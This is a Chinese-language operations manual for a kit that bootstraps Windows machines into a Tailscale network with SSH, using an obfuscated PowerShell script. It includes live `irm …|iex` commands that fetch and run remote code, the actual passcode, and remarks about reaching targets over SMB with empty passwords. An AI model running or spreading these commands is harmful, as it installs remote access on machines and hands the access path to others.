# Windows 远程引导 · 运维手册

用一行 PowerShell 把一台**只有图形界面、没有任何远程入口**的 Windows，变成 tailnet 里能 SSH 的机器。操作者只需要在目标机粘贴一行命令、输一个数字口令。

本文件夹是这套东西的**完整可复现版本**。

---

## 一、这份东西解决什么

| 场景 | 这套方案怎么处理 |
|---|---|
| 目标机只有 RDP 界面，但没开 RDP / 没密码 | 装 Tailscale + OpenSSH，之后走 SSH |
| SMB 空密码能进，但 `C$` 拒绝访问 | 放弃 SMB 中转，直接从目标机出网 |
| 以后还会来新的 Windows | 同一行命令，再来一台照样用 |
| 分发的命令可能被中间人掉包 | 命令里写全 `https://`；必要时改用密文分发 |

全程 **8 步无交互**，带进度条。唯一的人工输入是开头的口令。

---

## 二、怎么把代码拿到本机

网盘里的正文文件（`SKILL.md`、`README.md`、`pitfalls.md`、`setup.src.ps1`、`setup.ps1`）可以直接点开预览、按需下载。

但网盘对同名的 `assets` 目录和 `assets.zip` 有**重名过滤**，两者只会显示一个。所以推荐直接用这一个：

```
win-remote-bootstrap.zip   （42 KB，18 个文件）
```

解压后就是完整结构：

```
.
├── SKILL.md                      # 交给 AI 的入口说明（触发条件、流程、取舍）
├── README.md                     # 本文件
├── dist/
│   ├── setup.ps1                 # 实际托管的分发包（10262 字节）
│   └── 部署说明.md               # 给目标机操作者看的一页纸
├── credentials.json              # 本项目的实际凭据（authkey / 口令 / 盐 / IV）
├── up.sh                         # 一键恢复：入网 + 托管 + Funnel（见第五节）
├── assets/
│   ├── setup.src.ps1             # 可读模板，改逻辑改这里
│   └── credentials.template.json # 只含 salt/iv，跨环境沿用同一套密钥参数
├── scripts/
│   ├── init.py                   # 初始化凭据（一次性）
│   ├── make.py                   # 凭据 → 填模板 → 混淆，主入口
│   ├── build.py                  # 纯混淆器
│   ├── serve.py                  # 白名单托管，强制 UTF-8
│   ├── pack.py                   # 密文分发方案（备用）
│   ├── config.py                 # 凭据读写
│   └── up.sh                     # 控制端 Tailscale 用户态入网
└── references/
    └── pitfalls.md               # 239 行踩坑记录
```

---

## 三、在一台全新环境里跑起来

```bash
S=./scripts

# 1. 初始化凭据（一次性）。口令不传就自动生成 6 位随机数
python3 $S/init.py --authkey tskey-auth-xxxxxxxx --pubkey ~/.ssh/id_ed25519.pub

# 2. 生成发布版
python3 $S/make.py -o dist

# 3. 控制端入网（已入网则只检查状态）
bash $S/up.sh

# 4. 托管 + 开 Funnel
python3 $S/serve.py dist 8080 setup.ps1 &
tailscale funnel --bg 8080

# 5. 目标机上（管理员 PowerShell）
#    irm https://<节点名>.<tailnet>.ts.net/a|iex
```

`init.py` 第一次运行时会自动从 `assets/credentials.template.json` 拷走 salt / iv，所以**换台机器重建环境，已分发的命令依然有效**——只要口令和 authkey 不变。

凭据有两个位置：

| 位置 | 用途 | 权限 |
|---|---|---|
| 同目录 `credentials.json` | 唯一权威副本，换环境时直接拿它覆盖 | 网盘访问控制 |
| `~/.config/win-bootstrap/credentials.json` | 运行期读取 | 600 |

从网盘取回后：

```bash
mkdir -p ~/.config/win-bootstrap
cp credentials.json ~/.config/win-bootstrap/credentials.json
chmod 600 ~/.config/win-bootstrap/credentials.json
python3 scripts/make.py -o dist      # 应当复现出同样的 setup.ps1
```

`WIN_BOOTSTRAP_CONFIG` 可改路径。**这份 JSON 里是明文 authkey**，谁拿到它谁就能把任意设备拉进 tailnet，别外传。

---

## 三·补、沙箱掉线后一键恢复（up.sh）

控制端（Linux 沙箱）被回收或重启后，tailscaled 进程会没掉，表现为：

| 现象 | 原因 |
|---|---|
| `ssh sgl` 报 `Connection closed by UNKNOWN port 65535` | SOCKS5 `127.0.0.1:1055` 没人监听 |
| 公网 `irm` 拿 404 | Funnel 提供者随 tailscaled 一起消失 |
| `tailscale status` 报 `no tailscaled process found` | 同上 |

一条命令恢复：

```bash
bash up.sh                     # 在网盘目录下，或 scripts/up.sh
HOSTNAME_TS=mb-sandbox bash up.sh
DIST=/workspace/jetson-net/dist SERVE_PORT=8080 bash up.sh
```

五步，全幂等，重复执行只做检查：

1. 缺二进制就装 1.104.4 静态包
2. 起 tailscaled（`--tun=userspace-networking --socks5-server=127.0.0.1:1055`）
3. 未登录则用 authkey 入网；authkey 从 `$TAILSCALE_AUTHKEY` → `/root/.config/tailscale/authkey` → `~/.config/win-bootstrap/credentials.json` 依次取
4. 等 netmap 下发，打印节点表和 ping 结果（`PING_HOSTS` 可覆盖）
5. 起 `serve.py` 托管 + `tailscale funnel --bg 8080`，最后自检公网 200

实测输出（2026-11-02）：

```
==> [4/5] 节点视图
    100.113.237.37   desktop-sgl-4  windows  active; relay "nue"
    ping 100.113.237.37   : OK
    ping 100.67.55.35     : OK
==> [5/5] 托管 + Funnel
    公网自检: code=200 size=10262
```

> **注意**：第 4 步要多等几秒。刚起守护进程时 netmap 还没下发，`status` 只有本机一行，此时 ssh 会连到空的 65535 端口——这就是上面那个报错的根因，不是密钥问题。

---

## 四、本项目当前的分发命令

```powershell
irm https://spoo.me/7slQLv|iex
```

- 口令：**23187**
- 直连备用：`irm https://mb-sandbox.tailc12ece.ts.net/a|iex`
- 另一条短链：`irm https://clck.ru/3WoUUT|iex`
- 三条路径取到的内容逐字节一致：10262 字节，MD5 `a3e6b4d525d56edeb61c37d14bd1321e`

> ⚠️ **永远写全 `https://`**。PS 5.1 对不带协议的字符串按 `http://` 处理，先发一次明文请求；任何一个能改写这次响应的中间人都可以把 302 指向自己的地址，后面所有 TLS 保护全部作废。多打 8 个字符就能堵上。

---

## 五、口令与安全边界

```
用户输入 23187
  → 脚本内部 +2 → 23189
  → PBKDF2-HMAC-SHA1(salt, 300 万轮) → 32 字节密钥
  → AES-256-CBC 解密 → tskey-auth-xxx
  → 结果必须以 tskey- 开头，否则判为口令错误
```

- 脚本里既没有明文口令，也没有明文 authkey，只有一段密文
- 混淆（gzip + base64 + 三段切分）只防「一眼看懂」，**不是加密**，谁都能解包看源码
- 5 位数字的口令空间只有 10^5，单张消费级显卡约一分钟能扫完

> **真正的边界在 Tailscale 侧**：机器入网成功后，去控制台把这个 authkey 删掉重签一把。已入网的设备不受影响。这一条比任何混淆、任何迭代次数都管用。

如果分发渠道本身不可信（公开文档、第三方转发、陌生机器），改用密文方案：

```bash
python3 scripts/pack.py -o dist-sealed --url u.tn/xx
```

托管 `payload.txt`，让用户执行 `command.txt` 里那 296 个字符。短链厂商替换内容也解不开。

---

## 六、常用操作

| 想做什么 | 怎么做 |
|---|---|
| 换口令 | `init.py --passcode 新数字` → 重跑 `make.py`。**用户的命令不用改** |
| 换 authkey | `init.py --authkey 新 key` → 重跑 `make.py`，然后重新托管 |
| 改引导逻辑 | 改 `assets/setup.src.ps1` → 重跑 `make.py` |
| 给 authkey 加到期日 | `init.py --expires 20261231`，过期后脚本直接拒绝运行 |
| 查看当前配置 | `python3 scripts/init.py --show`（authkey 打码） |
| 沙箱重建后恢复 | `bash scripts/up.sh` + 重新 `funnel --bg`，域名不变 |

改了逻辑**不要**去动 `dist/setup.ps1`——那是压缩过的 7 行单串，改不动的。

---

## 七、排障

见 `references/pitfalls.md`。按症状索引，10 类：PS 5.1 编码、`Out-String` 在 37800 字符折行、短链对脚本 UA 返 HTML、Funnel 首开 8 次只成功 1 次、`pkill -f` 杀掉自己的 shell、`TransformFinalBlock` 要 `byte[]` 而 `irm` 给 `string`、Windows sshd 的 `administrators_authorized_keys` 权限等。每条都是真机实测的结论。

Funnel 相关的两条最常遇到：

- 公网地址突然 `connection refused` → 沙箱休眠把 tailscaled 杀了，重跑 `up.sh` + `funnel --bg 8080`
- 刚开 Funnel 时连不上 → ingress 注册有延迟，循环重试约 45 秒会稳定
